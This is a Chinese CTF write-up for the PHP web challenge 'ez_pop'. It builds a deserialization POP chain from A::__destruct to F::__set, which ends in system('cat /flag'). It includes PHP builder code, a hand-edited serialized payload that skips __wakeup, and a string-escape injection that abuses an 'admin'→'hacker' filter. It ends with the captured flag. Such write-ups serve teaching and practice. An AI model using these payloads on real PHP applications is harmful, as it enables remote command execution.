---
title: ez_pop
categories:
  - 2026极客
  - Web
tags:
  - PHP
  - 反序列化
  - POP链
  - 字符串逃逸
description: web 中等
abbrlink: 7362ade1
date: 2026-12-20 20:55:00
---

<!-- more -->

## 1. 源码信息

- 题目直接高亮源码，共 `A`–`F` 六个类
- 入口接收 GET 参数 `user`、`sign`，`new A($u, $s)` 后 `serialize`，再 `filter`，最后 `unserialize`
- `filter` 对整条序列化串做 `str_replace("admin", "hacker", $data)`，`admin` 5 字节，`hacker` 6 字节
- `B::__wakeup` 会把 `action` 置为 `null`，正常反序列化会打断链
- `F` 的 `flag_trigger` 是私有属性，`__set` 在属性名为 `flag_trigger` 时执行 `system($value)`

## 2. POP 链

- 题目提示利用顺序从上往下：`A` → `B` → `C` → `D` → `E` → `F`
- `A::__destruct` 拼接 `$this->sign`，`sign` 放 `B` 对象时触发 `B::__toString`
- `B::__toString` 要求 `action` 是带 `__invoke` 的对象，并把它当函数调用，指向 `C`
- `C::__invoke` 要求 `target` 有 `__call` 且没有 `method` 同名方法，调用 `$target->$method()`；`D` 没有 `noneed` 方法，触发 `D::__call`
- `D::__call` 访问 `$this->next->{$this->property}`，读取 `E` 不存在的属性，触发 `E::__get`
- `E::__get` 要求 `sink` 是 `F` 实例，把 `cmd` 赋给 `sink->flag_trigger`，触发 `F::__set`，执行 `system($cmd)`
- 构造代码（类定义照抄题目源码）：

```php
$f = new F();

$e = new E();
$e->sink = $f;
$e->cmd = 'cat /flag';

$d = new D();
$d->next = $e;
$d->property = 'dont know';

$c = new C();
$c->target = $d;
$c->method = 'noneed';

$b = new B();
$b->action = $c;

$a = new A('admin', $b);
echo serialize($a);
```

- `F::$flag_trigger` 是私有属性，类外赋不了值，序列化里保持默认 `N;`，执行时由 `E` 写进去
- 直接 `serialize($a)` 的输出：`B` 属性个数为 1，私有属性键名也没带 `\0`，不能直接用

![直接 serialize 的输出](01-serialize-payload.png)

- `B` 有 `__wakeup`，把 `O:1:"B":1:` 改成 `O:1:"B":2:` 且只给 `action` 一个属性，属性个数对不上时 `__wakeup` 不触发，`__destruct` 仍会执行
- 私有属性键名要补类名两侧的 `\0`，共 15 字节：`\0F\0flag_trigger`，放进 URL 时把 `\0` 换成 `%00`
- 改完后的 `B` 对象串：

```text
O:1:"B":2:{s:6:"action";O:1:"C":2:{s:6:"target";O:1:"D":2:{s:4:"next";O:1:"E":2:{s:4:"sink";O:1:"F":1:{s:15:"\0F\0flag_trigger";N;}s:3:"cmd";s:9:"cat /flag";}s:8:"property";s:9:"dont know";}s:6:"method";s:6:"noneed";}}
```

## 3. 字符串逃逸

- 直接把 `B` 对象串填进 `sign`，长度准确，PHP 只当普通字符串读，不会解析成对象
- 在 `sign` 里逃逸也不行：`sign` 是最后一个属性，后面只有 `}`，多出来的属性会让 `A:2` 数量不符；提前闭合 `A` 后新对象落在对象外，被当多余数据忽略
- 所以从第 1 个属性 `user` 逃逸，让逃出来的语法正好占住第 2 个属性槽 `sign`
- 注入串 `R` = `";s:4:"sign";` + `B` 对象串 + `}`，长度 230
- 设前面补 `k` 个 `admin`，服务端序列化的 `user` 声明长度为 `5k + 230`；替换后前段变成 `6k`，取 `k = 230` 时 `5k + 230 = 6k = 1380`
- PHP 按声明长度读完 230 个 `hacker`，紧跟的 `";` 闭合 `user`，后面的 `s:4:"sign";O:1:"B":2:...}` 正好成为 `A` 的第 2 个属性
- 原来自动生成的 `sign` 及其值变成尾部多余数据，被忽略；`sign` 参数随便传 `1`
- GET 发送：`user` = 230 个 `admin` + `";s:4:"sign";` + `B` 对象串 + `}`，`sign=1`
- 实测依次回显 `？！强强？！`、`666，还有第二关`、`马上就到了`、`还有一步`、`RCE:`，`__wakeup` 的提示没有出现
- 实例 `/flag` 内容末尾多一个 `}`（共 43 字节），原样输出为两个 `}`

![拿到 flag](02-get-flag.png)

`SYC{fe4a1cc3-560c-4375-b0bb-0decd3c67ce4}}`
